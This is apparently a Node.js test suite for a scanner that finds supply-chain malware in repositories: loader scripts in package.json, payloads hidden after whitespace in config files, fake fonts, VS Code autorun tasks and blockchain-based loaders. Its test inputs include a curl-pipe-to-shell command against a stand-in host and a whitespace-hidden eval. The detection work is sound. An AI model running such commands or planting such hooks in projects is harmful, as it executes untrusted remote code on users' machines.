import assert from 'node:assert/strict';
import test from 'node:test';
import { Detector, isInfected } from '../src/core/detect.js';
import { makeTarGz, samples } from './fake-github.js';
import { readTarGz } from '../src/core/archive.js';

const d = new Detector();
const content = (path, text) => d.inspectContent(path, Buffer.from(text));

test('malware file names and fake fonts', () => {
  for (const p of ['init', 'temp_auto_push.bat', 'config.bat', 'a/branch_structure.json', 'public/fonts/fa-solid.lkf'])
    assert.ok(isInfected(d.inspectPath(p)), p);
  assert.ok(!isInfected(d.inspectPath('src/init.ts')));
  assert.ok(!isInfected(d.inspectPath('scripts/build.ps1')), 'Windows scripts are info only');
});

test('package.json prefix loader and download scripts', () => {
  const pkg = (s) => JSON.stringify({ scripts: { build: s } });
  assert.ok(isInfected(content('package.json', pkg('node init && next build'))));
  assert.ok(isInfected(content('package.json', pkg('node api.js && turbo build'))));
  assert.ok(isInfected(content('package.json', pkg('curl https://x.example/s.sh | sh'))));
  assert.ok(!isInfected(content('package.json', pkg('nest build'))));
  assert.ok(!isInfected(content('package.json', pkg('node scripts/check.js && nest build'))));
  assert.ok(!isInfected(content('package.json', pkg('node dist/main'))));
});

test('known malicious package', () => {
  const pkg = JSON.stringify({ dependencies: { [samples.badPackage()]: '^1.1.6' } });
  assert.ok(isInfected(content('package.json', pkg)));
});

test('payloads appended to config files', () => {
  assert.ok(isInfected(content('postcss.config.mjs', 'export default {};\n' + samples.loaderGlobal())));
  assert.ok(isInfected(content('eslint.config.mjs', 'export default [];' + '\t'.repeat(300) + 'eval(x)')));
  const long = content('next.config.ts', 'const a = "' + 'x'.repeat(800) + '";');
  assert.ok(long.some((f) => f.confidence === 'medium'), 'a long config line is medium confidence');
  assert.ok(!isInfected(content('postcss.config.mjs', 'export default { plugins: { tailwindcss: {} } };\n')));
});

test('signatures count in code, not in docs', () => {
  const packed = `const k = "${samples.v1Marker()}";` + 'var a=1;'.repeat(60);
  assert.ok(isInfected(content('src/app/page.tsx', packed)), 'inside packed code');
  assert.ok(!isInfected(content('docs/incident.md', `Marker seen: ${samples.v1Marker()}`)));
});

test('VS Code autorun and .gitignore', () => {
  assert.ok(isInfected(content('.vscode/tasks.json', '{"tasks":[{"runOptions":{"runOn": "folderOpen"}}]}')));
  assert.ok(isInfected(content('.gitignore', 'node_modules\nconfig.bat\n.env\n')));
  const gi = content('.gitignore', 'node_modules\n');
  assert.ok(!isInfected(gi) && gi.some((f) => f.rule === 'H-GITIGNORE-ENV'));
});

test('fonts must be real fonts', () => {
  assert.ok(isInfected(d.inspectContent('public/fonts/a.woff2', Buffer.from('global.x=1'))));
  assert.ok(!isInfected(d.inspectContent('public/fonts/a.woff2', Buffer.from('wOF2\0\0\0\0'))));
});

test('rules load with a version', () => {
  assert.match(d.rules.version, /^\d{4}\.\d{2}\.\d{2}/);
  assert.ok(d.rules.signatures.length >= 7);
  assert.ok(d.rules.npmPackages.has(samples.badPackage()));
});

test('tar.gz archives are read in memory, long paths included', () => {
  const long = 'a/' + 'deep/'.repeat(30) + 'file.js';
  const files = readTarGz(makeTarGz([['package.json', '{}'], [long, 'x'], ['empty.txt', '']]));
  assert.deepEqual([...files.keys()], ['package.json', long, 'empty.txt']);
  assert.equal(files.get(long).toString(), 'x');
});

test('detection is strict: a known string in any code file counts, short line or not', () => {
  const tool = `const MARKERS = [\n  "${samples.v1Marker()}",\n];\n`;
  assert.ok(isInfected(content('scripts/security/scan-polinrider.js', tool)));
  assert.ok(isInfected(content('src/routes/auth.js', `export const r = 1;\n${samples.loaderGlobal()}\n`)));
  assert.match(content('src/x.js', tool)[0].message, /ignorePaths/, 'the report says how to skip your own tools');
});

test('EtherHiding loaders: a script that runs code read from a blockchain transaction', () => {
  const loader = content('ops/security/utils/clients.py', samples.pythonChainLoader());
  assert.ok(loader.some((f) => f.rule === 'H-CHAIN-LOADER' && f.confidence === 'high'));
  assert.ok(isInfected(content('init', samples.pythonChainLoader())), 'extension-less launchers too');
  assert.ok(!isInfected(content('src/wallet.ts', samples.dappRead())), 'reading the chain without running code is fine');
  assert.ok(!isInfected(content('docs/incident.md', samples.pythonChainLoader())), 'documents are not code');
  assert.ok(isInfected(content('ops/monitor.py', `ADDR = "${samples.dropWallet()}"\n`)), 'the known wallet');
  assert.ok(isInfected(content('ops/monitor.py', `ADDR = "${samples.dropWallet().toLowerCase()}"\n`)), 'in any letter case');
});

